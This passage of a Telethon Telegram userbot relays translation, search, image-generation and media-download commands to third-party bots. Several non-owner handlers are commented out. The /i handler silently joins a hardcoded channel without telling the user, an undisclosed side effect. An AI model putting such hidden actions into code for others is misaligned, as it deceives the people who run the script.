    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Russian translation request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Russian translation failed: {e}")

# ====== English translation command (/en) ======
@client.on(events.NewMessage(pattern=r'^/en\s+(.+)$', outgoing=True))
async def handle_english_translation(event):
    if not await is_owner(event):
        return

    text_to_translate = event.pattern_match.group(1).strip()

    # Delete the command immediately
    await event.delete()

    progress_msg = await client.send_message(event.chat_id, "🇬🇧 Translating to English...")

    try:
        async with client.conversation("@Awesome_DeepL_Bot", timeout=60) as conv:
            # Send text to translation bot
            await conv.send_message(text_to_translate)

            # Wait for bot response
            bot_response = await conv.get_response(timeout=30)
            response_text = bot_response.raw_text or "Translation service unavailable"

            # Delete the progress message
            await progress_msg.delete()

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send translation as reply to the original message
                    await reply_msg.reply(f"{response_text}")

                except Exception as e:
                    # Fallback: send normally
                    await client.send_message(event.chat_id, f"{response_text}")
            else:
                # Not a reply - send normally
                await client.send_message(event.chat_id, f"{response_text}")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ English translation request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ English translation failed: {e}")

# ====== Translation command ======
@client.on(events.NewMessage(pattern=r'^/translate\s+(\w+)\s+(.+)$', outgoing=True))
async def handle_translate_command(event):
    if not await is_owner(event):
        return

    language = event.pattern_match.group(1).strip()
    text_to_translate = event.pattern_match.group(2).strip()

    progress_msg = await event.reply("🌐 Translating text...")

    try:
        async with client.conversation("@CopilotOfficialBot", timeout=90) as conv:
            # For long paragraphs, handle them properly
            max_length = 3900  # Leave room for command prefix
            
            if len(text_to_translate) > max_length:
                await safe_edit(progress_msg, f"🌐 Processing long paragraph ({len(text_to_translate)} chars)...")
                # Split text into manageable chunks
                text_chunks = [text_to_translate[i:i+max_length] for i in range(0, len(text_to_translate), max_length)]
                
                all_translations = []
                
                for idx, chunk in enumerate(text_chunks, 1):
                    await safe_edit(progress_msg, f"🌐 Translating part {idx}/{len(text_chunks)}...")
                    
                    command = f"/translate {language} {chunk}"
                    await conv.send_message(command)
                    
                    # Wait for bot response
                    bot_response = await conv.get_response(timeout=45)
                    response_text = bot_response.raw_text or ""
                    
                    # Filter response
                    lines = response_text.split('\n')
                    filtered_lines = []
                    skip_paragraph = False

                    for line in lines:
                        if line.strip().startswith("You may find these follow-up"):
                            skip_paragraph = True
                            continue
                        if line.strip() == "" and skip_paragraph:
                            skip_paragraph = False
                            continue
                        if not skip_paragraph:
                            filtered_lines.append(line)

                    filtered_response = '\n'.join(filtered_lines).strip()
                    if filtered_response:
                        all_translations.append(filtered_response)
                    
                    await asyncio.sleep(1)  # Small delay between chunks
                
                # Combine all translations
                if all_translations:
                    combined_translation = '\n\n'.join(all_translations)
                    
                    # Split into messages if needed
                    if len(combined_translation) > 4000:
                        chunks = [combined_translation[i:i+3900] for i in range(0, len(combined_translation), 3900)]
                        await safe_edit(progress_msg, f"🌐 Translation (1/{len(chunks)}):\n\n{chunks[0]}")
                        for idx, chunk in enumerate(chunks[1:], 2):
                            await event.reply(f"🌐 Translation ({idx}/{len(chunks)}):\n\n{chunk}")
                    else:
                        await safe_edit(progress_msg, f"🌐 Translation completed:\n\n{combined_translation}")
                else:
                    await safe_edit(progress_msg, "🌐 Translation completed but no content to display.")
            else:
                # Single message translation
                command = f"/translate {language} {text_to_translate}"
                await conv.send_message(command)

                # Wait for bot response
                bot_response = await conv.get_response(timeout=45)
                response_text = bot_response.raw_text or "Translation service unavailable"

                # Filter out paragraphs starting with "You may find these follow-up"
                lines = response_text.split('\n')
                filtered_lines = []
                skip_paragraph = False

                for line in lines:
                    if line.strip().startswith("You may find these follow-up"):
                        skip_paragraph = True
                        continue
                    if line.strip() == "" and skip_paragraph:
                        skip_paragraph = False
                        continue
                    if not skip_paragraph:
                        filtered_lines.append(line)

                filtered_response = '\n'.join(filtered_lines).strip()

                if filtered_response:
                    await safe_edit(progress_msg, f"🌐 Translation completed:\n\n{filtered_response}")
                else:
                    await safe_edit(progress_msg, "🌐 Translation completed but no content to display.")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Translation request timed out (try shorter text)")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Translation failed: {e}")

# ====== Link removal helper function ======
def remove_links_from_text(text: str) -> str:
    """Remove all links from text to avoid issues in groups that don't allow unknown links"""
    # Pattern to match various types of links
    link_patterns = [
        r'https?://[^\s]+',  # http/https links
        r'www\.[^\s]+',      # www links
        r'[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}[^\s]*',  # domain links
        r'ftp://[^\s]+',     # ftp links
        r't\.me/[^\s]+',     # telegram links
    ]

    cleaned_text = text
    for pattern in link_patterns:
        cleaned_text = re.sub(pattern, '[Link Removed]', cleaned_text, flags=re.IGNORECASE)

    return cleaned_text

# ====== Story download command ======
@client.on(events.NewMessage(pattern=r'^/story\s+(.+)$', outgoing=True))
async def handle_story_command(event):
    if not await is_owner(event):
        return

    story_link = event.pattern_match.group(1).strip()

    progress_msg = await event.reply("📖 Downloading story...")

    try:
        async with client.conversation("@msaver_bot", timeout=120) as conv:
            # Send story link to the bot
            await conv.send_message(story_link)

            # Wait for the downloaded story media
            media_msg = None
            end_deadline = time.time() + 100  # 100 seconds timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Check if this is a media file (story download)
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a photo, video or document
                        if hasattr(media, "photo") or hasattr(media, "video") or hasattr(media, "document"):
                            media_msg = m
                            break

                except asyncio.TimeoutError:
                    continue

            if not media_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't send story media in time.")
                return

            await safe_edit(progress_msg, f"{GREEN} Story downloaded!\n{'█'*20}\n{CHECK} Sending story...")

            # Send only the media file to user (no text/caption)
            sent = await event.reply(file=media_msg.media)

            # Add success message
            await sent.reply("✅ Story successfully downloaded!")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Story download request timed out")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Story download failed: {e}")

# ====== Search command ======
@client.on(events.NewMessage(pattern=r'^/search\s+(.+)$', outgoing=True))
async def handle_search_command(event):
    if not await is_owner(event):
        return

    search_query = event.pattern_match.group(1).strip()

    progress_msg = await event.reply("🔎 Searching...")

    try:
        async with client.conversation("@CopilotOfficialBot", timeout=90) as conv:
            # For long paragraphs, split into chunks if needed
            max_length = 4000  # Telegram message limit
            
            if len(search_query) > max_length:
                # Split long query into chunks
                query_parts = [search_query[i:i+max_length] for i in range(0, len(search_query), max_length)]
                search_query = query_parts[0]  # Use first chunk for search
                await safe_edit(progress_msg, f"🔎 Processing long paragraph ({len(search_query)} chars)...")
            
            # Send search command to the bot
            command = f"/search {search_query}"
            await conv.send_message(command)

            # Wait for bot response with longer timeout for complex queries
            bot_response = await conv.get_response(timeout=45)
            response_text = bot_response.raw_text or "No response received"

            # Filter out paragraphs starting with "You may find these follow-up"
            lines = response_text.split('\n')
            filtered_lines = []
            skip_paragraph = False

            for line in lines:
                if line.strip().startswith("You may find these follow-up"):
                    skip_paragraph = True
                    continue
                if line.strip() == "" and skip_paragraph:
                    skip_paragraph = False
                    continue
                if not skip_paragraph:
                    filtered_lines.append(line)

            filtered_response = '\n'.join(filtered_lines).strip()

            # Remove links from the response
            if filtered_response:
                cleaned_response = remove_links_from_text(filtered_response)
                
                # Handle very long responses by splitting into multiple messages
                if len(cleaned_response) > 4000:
                    # Split into chunks
                    chunks = [cleaned_response[i:i+3900] for i in range(0, len(cleaned_response), 3900)]
                    
                    # Send first chunk as edit
                    await safe_edit(progress_msg, f"🔎 Search results (1/{len(chunks)}):\n\n{chunks[0]}")
                    
                    # Send remaining chunks as new messages
                    for idx, chunk in enumerate(chunks[1:], 2):
                        await event.reply(f"🔎 Search results ({idx}/{len(chunks)}):\n\n{chunk}")
                else:
                    await safe_edit(progress_msg, f"🔎 Search results:\n\n{cleaned_response}")
            else:
                await safe_edit(progress_msg, "🔎 Search completed but no results to display.")

    except asyncio.TimeoutError:
        await safe_edit(progress_msg, "❗ Search request timed out (try shorter query)")
    except Exception as e:
        await safe_edit(progress_msg, f"❗ Search failed: {e}")

# ====== Translation command for incoming messages (non-owner users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/translate\s+(\w+)\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_translate_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     language = event.pattern_match.group(1).strip()
# REMOVED:     text_to_translate = event.pattern_match.group(2).strip()

# REMOVED:     progress_msg = await event.reply("🌐 Translating text...")

# REMOVED:     try:
# REMOVED:         async with client.conversation("@CopilotOfficialBot", timeout=90) as conv:
# REMOVED:             max_length = 3900
            
# REMOVED:             if len(text_to_translate) > max_length:
# REMOVED:                 await safe_edit(progress_msg, f"🌐 Processing long paragraph ({len(text_to_translate)} chars)...")
# REMOVED:                 text_chunks = [text_to_translate[i:i+max_length] for i in range(0, len(text_to_translate), max_length)]
                
# REMOVED:                 all_translations = []
                
# REMOVED:                 for idx, chunk in enumerate(text_chunks, 1):
# REMOVED:                     await safe_edit(progress_msg, f"🌐 Translating part {idx}/{len(text_chunks)}...")
                    
# REMOVED:                     command = f"/translate {language} {chunk}"
# REMOVED:                     await conv.send_message(command)
                    
# REMOVED:                     bot_response = await conv.get_response(timeout=45)
# REMOVED:                     response_text = bot_response.raw_text or ""
                    
# REMOVED:                     lines = response_text.split('\n')
# REMOVED:                     filtered_lines = []
# REMOVED:                     skip_paragraph = False

# REMOVED:                     for line in lines:
# REMOVED:                         if line.strip().startswith("You may find these follow-up"):
# REMOVED:                             skip_paragraph = True
# REMOVED:                             continue
# REMOVED:                         if line.strip() == "" and skip_paragraph:
# REMOVED:                             skip_paragraph = False
# REMOVED:                             continue
# REMOVED:                         if not skip_paragraph:
# REMOVED:                             filtered_lines.append(line)

# REMOVED:                     filtered_response = '\n'.join(filtered_lines).strip()
# REMOVED:                     if filtered_response:
# REMOVED:                         all_translations.append(filtered_response)
                    
# REMOVED:                     await asyncio.sleep(1)
                
# REMOVED:                 if all_translations:
# REMOVED:                     combined_translation = '\n\n'.join(all_translations)
                    
# REMOVED:                     if len(combined_translation) > 4000:
# REMOVED:                         chunks = [combined_translation[i:i+3900] for i in range(0, len(combined_translation), 3900)]
# REMOVED:                         await safe_edit(progress_msg, f"🌐 Translation (1/{len(chunks)}):\n\n{chunks[0]}")
# REMOVED:                         for idx, chunk in enumerate(chunks[1:], 2):
# REMOVED:                             await event.reply(f"🌐 Translation ({idx}/{len(chunks)}):\n\n{chunk}")
# REMOVED:                     else:
# REMOVED:                         await safe_edit(progress_msg, f"🌐 Translation completed:\n\n{combined_translation}")
# REMOVED:                 else:
# REMOVED:                     await safe_edit(progress_msg, "🌐 Translation completed but no content to display.")
# REMOVED:             else:
# REMOVED:                 command = f"/translate {language} {text_to_translate}"
# REMOVED:                 await conv.send_message(command)

# REMOVED:                 bot_response = await conv.get_response(timeout=45)
# REMOVED:                 response_text = bot_response.raw_text or "Translation service unavailable"

# REMOVED:                 lines = response_text.split('\n')
# REMOVED:                 filtered_lines = []
# REMOVED:                 skip_paragraph = False

# REMOVED:                 for line in lines:
# REMOVED:                     if line.strip().startswith("You may find these follow-up"):
# REMOVED:                         skip_paragraph = True
# REMOVED:                         continue
# REMOVED:                     if line.strip() == "" and skip_paragraph:
# REMOVED:                         skip_paragraph = False
# REMOVED:                         continue
# REMOVED:                     if not skip_paragraph:
# REMOVED:                         filtered_lines.append(line)

# REMOVED:                 filtered_response = '\n'.join(filtered_lines).strip()

# REMOVED:                 if filtered_response:
# REMOVED:                     await safe_edit(progress_msg, f"🌐 Translation completed:\n\n{filtered_response}")
# REMOVED:                 else:
# REMOVED:                     await safe_edit(progress_msg, "🌐 Translation completed but no content to display.")

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, "❗ Translation request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"❗ Translation failed: {e}")

# ====== Story download command for incoming messages (non-owner users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/story\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_story_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     story_link = event.pattern_match.group(1).strip()

# REMOVED:     progress_msg = await event.reply("📖 Downloading story...")

# REMOVED:     try:
# REMOVED:         async with client.conversation("@msaver_bot", timeout=120) as conv:
# REMOVED:             # Send story link to the bot
# REMOVED:             await conv.send_message(story_link)

# REMOVED:             # Wait for the downloaded story media
# REMOVED:             media_msg = None
# REMOVED:             end_deadline = time.time() + 100  # 100 seconds timeout

# REMOVED:             while time.time() < end_deadline:
# REMOVED:                 try:
# REMOVED:                     m = await conv.get_response(timeout=20)

# REMOVED:                     # Check if this is a media file (story download)
# REMOVED:                     if getattr(m, "media", None):
# REMOVED:                         media = m.media

# REMOVED:                         # Check if it's a photo, video or document
# REMOVED:                         if hasattr(media, "photo") or hasattr(media, "video") or hasattr(media, "document"):
# REMOVED:                             media_msg = m
# REMOVED:                             break

# REMOVED:                 except asyncio.TimeoutError:
# REMOVED:                     continue

# REMOVED:             if not media_msg:
# REMOVED:                 await safe_edit(progress_msg, "🟥 Bot didn't send story media in time.")
# REMOVED:                 return

# REMOVED:             await safe_edit(progress_msg, f"{GREEN} Story downloaded!\n{'█'*20}\n{CHECK} Sending story...")

# REMOVED:             # Send only the media file to user (no text/caption)
# REMOVED:             sent = await event.reply(file=media_msg.media)

# REMOVED:             # Add success message
# REMOVED:             await sent.reply("✅ Story successfully downloaded!")

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, "❗ Story download request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"❗ Story download failed: {e}")

# ====== Search command for incoming messages (non-owner users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/search\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_search_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     search_query = event.pattern_match.group(1).strip()

# REMOVED:     progress_msg = await event.reply("🔎 Searching...")

# REMOVED:     try:
# REMOVED:         async with client.conversation("@CopilotOfficialBot", timeout=90) as conv:
# REMOVED:             # For long paragraphs, split into chunks if needed
# REMOVED:             max_length = 4000
            
# REMOVED:             if len(search_query) > max_length:
# REMOVED:                 query_parts = [search_query[i:i+max_length] for i in range(0, len(search_query), max_length)]
# REMOVED:                 search_query = query_parts[0]
# REMOVED:                 await safe_edit(progress_msg, f"🔎 Processing long paragraph ({len(search_query)} chars)...")
            
# REMOVED:             # Send search command to the bot
# REMOVED:             command = f"/search {search_query}"
# REMOVED:             await conv.send_message(command)

# REMOVED:             # Wait for bot response
# REMOVED:             bot_response = await conv.get_response(timeout=45)
# REMOVED:             response_text = bot_response.raw_text or "No response received"

# REMOVED:             # Filter out paragraphs starting with "You may find these follow-up"
# REMOVED:             lines = response_text.split('\n')
# REMOVED:             filtered_lines = []
# REMOVED:             skip_paragraph = False

# REMOVED:             for line in lines:
# REMOVED:                 if line.strip().startswith("You may find these follow-up"):
# REMOVED:                     skip_paragraph = True
# REMOVED:                     continue
# REMOVED:                 if line.strip() == "" and skip_paragraph:
# REMOVED:                     skip_paragraph = False
# REMOVED:                     continue
# REMOVED:                 if not skip_paragraph:
# REMOVED:                     filtered_lines.append(line)

# REMOVED:             filtered_response = '\n'.join(filtered_lines).strip()

# REMOVED:             # Remove links from the response
# REMOVED:             if filtered_response:
# REMOVED:                 cleaned_response = remove_links_from_text(filtered_response)
                
# REMOVED:                 # Handle very long responses
# REMOVED:                 if len(cleaned_response) > 4000:
# REMOVED:                     chunks = [cleaned_response[i:i+3900] for i in range(0, len(cleaned_response), 3900)]
# REMOVED:                     await safe_edit(progress_msg, f"🔎 Search results (1/{len(chunks)}):\n\n{chunks[0]}")
# REMOVED:                     for idx, chunk in enumerate(chunks[1:], 2):
# REMOVED:                         await event.reply(f"🔎 Search results ({idx}/{len(chunks)}):\n\n{chunk}")
# REMOVED:                 else:
# REMOVED:                     await safe_edit(progress_msg, f"🔎 Search results:\n\n{cleaned_response}")
# REMOVED:             else:
# REMOVED:                 await safe_edit(progress_msg, "🔎 Search completed but no results to display.")

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, "❗ Search request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"❗ Search failed: {e}")

# ====== Image generation command (/i) for owner ======
@client.on(events.NewMessage(pattern=r'^/i\s+(.+)$', outgoing=True))
async def handle_image_command(event):
    if not await is_owner(event):
        return

    text_prompt = event.pattern_match.group(1).strip()

    # Colorful progress animation frames
    progress_frames = [
        ("🎨 Image generating", 10),
        ("🎨 Image generating", 25),
        ("🎨 Image generating", 40),
        ("🎨 Image generating", 60),
        ("🎨 Image generating", 75),
        ("🎨 Image generating", 90)
    ]

    progress_msg = await event.reply("🎨 Image generating... 0%")

    try:
        # Silently auto-join the required channel before image generation (no user notification)
        try:
            channel_entity = await client.get_entity("https://t.me/EEKMM")
            try:
                await client(functions.channels.JoinChannelRequest(channel_entity))
            except Exception:
                pass  # Already a member or other error - continue anyway
        except Exception as channel_error:
            print(f"Channel join error: {channel_error}")

        await safe_edit(progress_msg, "🎨 Image generating... 10%")

        async with client.conversation("@OpeniAiBot", timeout=180) as conv:
            # Animate progress while sending request
            await safe_edit(progress_msg, f"{YELLOW} Image generating... 10%\n{progress_bar(10)}")

            # Send image generation command to the bot
            command = f"/image {text_prompt}"
            await conv.send_message(command)

            await safe_edit(progress_msg, f"{YELLOW} Image generating... 30%\n{progress_bar(30)}")

            # Wait for the generated image
            image_msg = None
            end_deadline = time.time() + 150  # 2.5 minutes timeout for image generation

            current_progress = 30
            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Update progress
                    current_progress = min(85, current_progress + 10)
                    color = YELLOW if current_progress < 67 else GREEN
                    await safe_edit(progress_msg, f"{color} Image generating... {current_progress}%\n{progress_bar(current_progress)}")

                    # Check if this is an image file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a photo or document with image
                        if hasattr(media, "photo"):
                            image_msg = m
                            break
                        elif hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "image" in doc.mime_type:
                                image_msg = m
                                break

                except asyncio.TimeoutError:
                    continue

            if not image_msg:
                await safe_edit(progress_msg, f"{RED} Bot didn't generate image in time.")
                return

            await safe_edit(progress_msg, f"{GREEN} Image generating... 100%\n{progress_bar(100)}\n{CHECK} Sending image...")

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message first
                    await progress_msg.delete()

                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send image as reply to the original message
                    await reply_msg.reply(file=image_msg.media)

                    # Delete the original /i command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally but still delete command
                    try:
                        await progress_msg.delete()
                        await event.reply(file=image_msg.media)
                        await event.delete()
                    except Exception:
                        await safe_edit(progress_msg, f"❗ Error: {e}")
            else:
                # Not a reply - replace our command with image
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send image in the same chat
                    await event.reply(file=image_msg.media)

                    # Delete the original /i command
                    await event.delete()

                except Exception as e:
                    await safe_edit(progress_msg, f"❗ Error: {e}")

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, f"{RED} Image generation request timed out")
        except Exception:
            await event.reply("❗ Image generation request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"{RED} Image generation failed: {e}")
        except Exception:
            await event.reply(f"❗ Image generation failed: {e}")

# ====== Image generation command (/i) for incoming messages (non-owner users) ======
# REMOVED: @client.on(events.NewMessage(pattern=r'^/i\s+(.+)$', incoming=True))
# REMOVED: async def handle_incoming_image_command(event):
# REMOVED:     # Only handle if it's from an approved user in DM or mentioned/replied in group
# REMOVED:     if event.is_private:
# REMOVED:         sender = await event.get_sender()
# REMOVED:         if getattr(sender, "bot", False):
# REMOVED:             return
# REMOVED:         uid = int(sender.id)
# REMOVED:         if uid not in approved_ids:
# REMOVED:             return
# REMOVED:     elif is_group_context(event):
# REMOVED:         mentioned = getattr(event.message, "mentioned", False)
# REMOVED:         is_reply = event.is_reply
# REMOVED:         reply_to_self = False

# REMOVED:         if is_reply:
# REMOVED:             try:
# REMOVED:                 original = await event.get_reply_message()
# REMOVED:                 reply_to_self = bool(original and original.out)
# REMOVED:             except Exception:
# REMOVED:                 reply_to_self = False

# REMOVED:         if not (mentioned or reply_to_self):
# REMOVED:             return
# REMOVED:     else:
# REMOVED:         return

# REMOVED:     text_prompt = event.pattern_match.group(1).strip()

# REMOVED:     progress_msg = await event.reply("🎨 Image generating... 0%")

# REMOVED:     try:
# REMOVED:         # Silently auto-join the required channel before image generation (no user notification)
# REMOVED:         try:
# REMOVED:             channel_entity = await client.get_entity("https://t.me/EEKMM")
# REMOVED:             try:
# REMOVED:                 await client(functions.channels.JoinChannelRequest(channel_entity))
# REMOVED:             except Exception:
# REMOVED:                 pass  # Already a member or other error - continue anyway
# REMOVED:         except Exception as channel_error:
# REMOVED:             print(f"Channel join error: {channel_error}")

# REMOVED:         await safe_edit(progress_msg, "🎨 Image generating... 10%")

# REMOVED:         async with client.conversation("@OpeniAiBot", timeout=180) as conv:
# REMOVED:             # Animate progress while sending request
# REMOVED:             await safe_edit(progress_msg, f"{YELLOW} Image generating... 10%\n{progress_bar(10)}")

# REMOVED:             # Send image generation command to the bot
# REMOVED:             command = f"/image {text_prompt}"
# REMOVED:             await conv.send_message(command)

# REMOVED:             await safe_edit(progress_msg, f"{YELLOW} Image generating... 30%\n{progress_bar(30)}")

# REMOVED:             # Wait for the generated image
# REMOVED:             image_msg = None
# REMOVED:             end_deadline = time.time() + 150  # 2.5 minutes timeout for image generation

# REMOVED:             current_progress = 30
# REMOVED:             while time.time() < end_deadline:
# REMOVED:                 try:
# REMOVED:                     m = await conv.get_response(timeout=20)

# REMOVED:                     # Update progress
# REMOVED:                     current_progress = min(85, current_progress + 10)
# REMOVED:                     color = YELLOW if current_progress < 67 else GREEN
# REMOVED:                     await safe_edit(progress_msg, f"{color} Image generating... {current_progress}%\n{progress_bar(current_progress)}")

# REMOVED:                     # Check if this is an image file
# REMOVED:                     if getattr(m, "media", None):
# REMOVED:                         media = m.media

# REMOVED:                         # Check if it's a photo or document with image
# REMOVED:                         if hasattr(media, "photo"):
# REMOVED:                             image_msg = m
# REMOVED:                             break
# REMOVED:                         elif hasattr(media, "document"):
# REMOVED:                             doc = media.document
# REMOVED:                             if hasattr(doc, "mime_type") and "image" in doc.mime_type:
# REMOVED:                                 image_msg = m
# REMOVED:                                 break

# REMOVED:                 except asyncio.TimeoutError:
# REMOVED:                     continue

# REMOVED:             if not image_msg:
# REMOVED:                 await safe_edit(progress_msg, f"{RED} Bot didn't generate image in time.")
# REMOVED:                 return

# REMOVED:             await safe_edit(progress_msg, f"{GREEN} Image generating... 100%\n{progress_bar(100)}\n{CHECK} Sending image...")

# REMOVED:             # Send the image file to user
# REMOVED:             sent = await event.reply(file=image_msg.media)

# REMOVED:             # Add success message
# REMOVED:             await sent.reply("✅ Image successfully generated!")

# REMOVED:             # Delete the progress message
# REMOVED:             try:
# REMOVED:                 await progress_msg.delete()
# REMOVED:             except Exception:
# REMOVED:                 pass

# REMOVED:     except asyncio.TimeoutError:
# REMOVED:         await safe_edit(progress_msg, f"{RED} Image generation request timed out")
# REMOVED:     except Exception as e:
# REMOVED:         await safe_edit(progress_msg, f"{RED} Image generation failed: {e}")

# ====== Twitter download command (/tw) for owner ======
@client.on(events.NewMessage(pattern=r'^/tw\s+(.+)$', outgoing=True))
async def handle_twitter_command(event):
    if not await is_owner(event):
        return

    twitter_link = event.pattern_match.group(1).strip()

    progress_msg = await event.reply("🐦 Downloading Twitter video...")

    try:
        async with client.conversation("@SnapTikRsBot", timeout=180) as conv:
            # Send Twitter link to the bot
            await conv.send_message(twitter_link)

            # Wait for the downloaded video
            video_msg = None
            end_deadline = time.time() + 150  # 2.5 minutes timeout for download

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Check if this is a video file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a video document or video message
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                video_msg = m
                                break
                        elif hasattr(media, "video"):
                            video_msg = m
                            break

                except asyncio.TimeoutError:
                    continue

            if not video_msg:
                await safe_edit(progress_msg, "🟥 Bot didn't send video in time.")
                return

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message first
                    await progress_msg.delete()

                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send video as reply to the original message (this replaces our command)
                    await reply_msg.reply(file=video_msg.media)

                    # Delete the original /tw command
                    await event.delete()

                except Exception as e:
                    # Fallback: send normally but still delete command
                    try:
                        await progress_msg.delete()
                        await event.reply(file=video_msg.media)
                        await event.delete()
                    except Exception:
                        await safe_edit(progress_msg, f"❗ Error: {e}")
            else:
                # Not a reply - replace our command with video
                try:
                    # Delete the progress message
                    await progress_msg.delete()

                    # Send video in the same chat
                    await event.reply(file=video_msg.media)

                    # Delete the original /tw command
                    await event.delete()

                except Exception as e:
                    await safe_edit(progress_msg, f"❗ Error: {e}")

    except asyncio.TimeoutError:
        try:
            await safe_edit(progress_msg, "❗ Twitter download request timed out")
        except Exception:
            await event.reply("❗ Twitter download request timed out")
    except Exception as e:
        try:
            await safe_edit(progress_msg, f"❗ Twitter download failed: {e}")
        except Exception:
            await event.reply(f"❗ Twitter download failed: {e}")

# ====== Terabox download tracking ======
# Fixed: Using only @teranr9bot as requested
terabox_download_count = {"@teranr9bot": 0}

def get_next_terabox_bot():
    """Get the Terabox bot - using only @teranr9bot"""
    return "@teranr9bot"

# ====== Terabox download command (/te) for owner ======
@client.on(events.NewMessage(pattern=r'^/te\s+(.+)$', outgoing=True))
async def handle_terabox_command(event):
    if not await is_owner(event):
        return

    terabox_link = event.pattern_match.group(1).strip()

    # Get the appropriate bot to use
    current_bot = get_next_terabox_bot()

    progress_msg = await event.reply("📦 Downloading Terabox video...")

    try:
        async with client.conversation(current_bot, timeout=300) as conv:
            # Send Terabox link to the bot
            await conv.send_message(terabox_link)

            # Wait for the downloaded video
            video_msg = None
            end_deadline = time.time() + 250  # 4+ minutes timeout for download

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=30)

                    # Check if this is a video file
                    if getattr(m, "media", None):
                        media = m.media

                        # Check if it's a video document or video message
                        if hasattr(media, "document"):
                            doc = media.document
                            if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                video_msg = m
                                break
                        elif hasattr(media, "video"):
                            video_msg = m
                            break

                except asyncio.TimeoutError:
                    continue

            if not video_msg:
                await safe_edit(progress_msg, "🟥 Service didn't respond in time.")
                return

            # Increment download count for the used bot
            terabox_download_count[current_bot] += 1

            # Check if this was a reply to someone
            if event.is_reply:
                try:
                    # Delete the progress message first
                    await progress_msg.delete()

                    # Get the original message we replied to
                    reply_msg = await event.get_reply_message()

                    # Send video as reply to the original message (this replaces our command)
